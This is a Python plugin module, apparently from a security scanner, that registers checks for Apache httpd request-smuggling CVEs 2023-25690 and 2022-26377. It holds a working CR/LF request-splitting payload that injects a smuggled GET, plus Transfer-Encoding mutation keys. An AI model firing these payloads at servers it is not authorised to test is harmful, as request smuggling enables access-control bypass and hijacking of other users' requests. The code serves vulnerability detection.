"""Apache httpd request-smuggling / splitting plugins."""
from __future__ import annotations

from ..core import RequestSpec
from ..fingerprint import CVEPlugin, lt, register
from ..oracle import run_bytes


def _cve_2023_25690_probe(target, ctx, cfg, baseline):
    # mod_proxy + a broad RewriteRule/ProxyPassMatch that reflects user-supplied
    # request-target data into the proxied URL -> inject encoded CR/LF to split a
    # smuggled request to the backend. Entirely config-dependent.
    inj = (f"{ctx.path}%20HTTP/1.1%0d%0aHost:%20{ctx.host}%0d%0a"
           f"%0d%0aGET%20/{ctx.canary}")
    primary = RequestSpec(method="GET", path=inj, host_header=ctx.host).build()
    victim = RequestSpec(method="GET", path=ctx.path, host_header=ctx.host).build()
    return run_bytes(target, ctx, primary, cfg, baseline, kind="differential",
                     victim=victim, cls="CVE", needs_sticky=True,
                     title="Apache mod_proxy RewriteRule CR/LF request splitting")


register(CVEPlugin(
    cve="CVE-2023-25690",
    product="apache",
    title="mod_proxy + broad RewriteRule/ProxyPassMatch request splitting",
    affected="Apache httpd 2.4.0-2.4.55 (fixed 2.4.56)",
    references=["https://nvd.nist.gov/vuln/detail/CVE-2023-25690"],
    needs_sticky=True,
    probe=_cve_2023_25690_probe,
    version_affected=lambda v: lt(v, "2.4.56"),
))

register(CVEPlugin(
    cve="CVE-2022-26377",
    product="apache",
    title="mod_proxy_ajp request smuggling to AJP backend",
    affected="Apache httpd 2.4.x (fixed 2.4.54)",
    references=["https://nvd.nist.gov/vuln/detail/CVE-2022-26377"],
    mutation_keys=("te.dup_valid_last", "te.comma_identity"),
    version_affected=lambda v: lt(v, "2.4.54"),
))
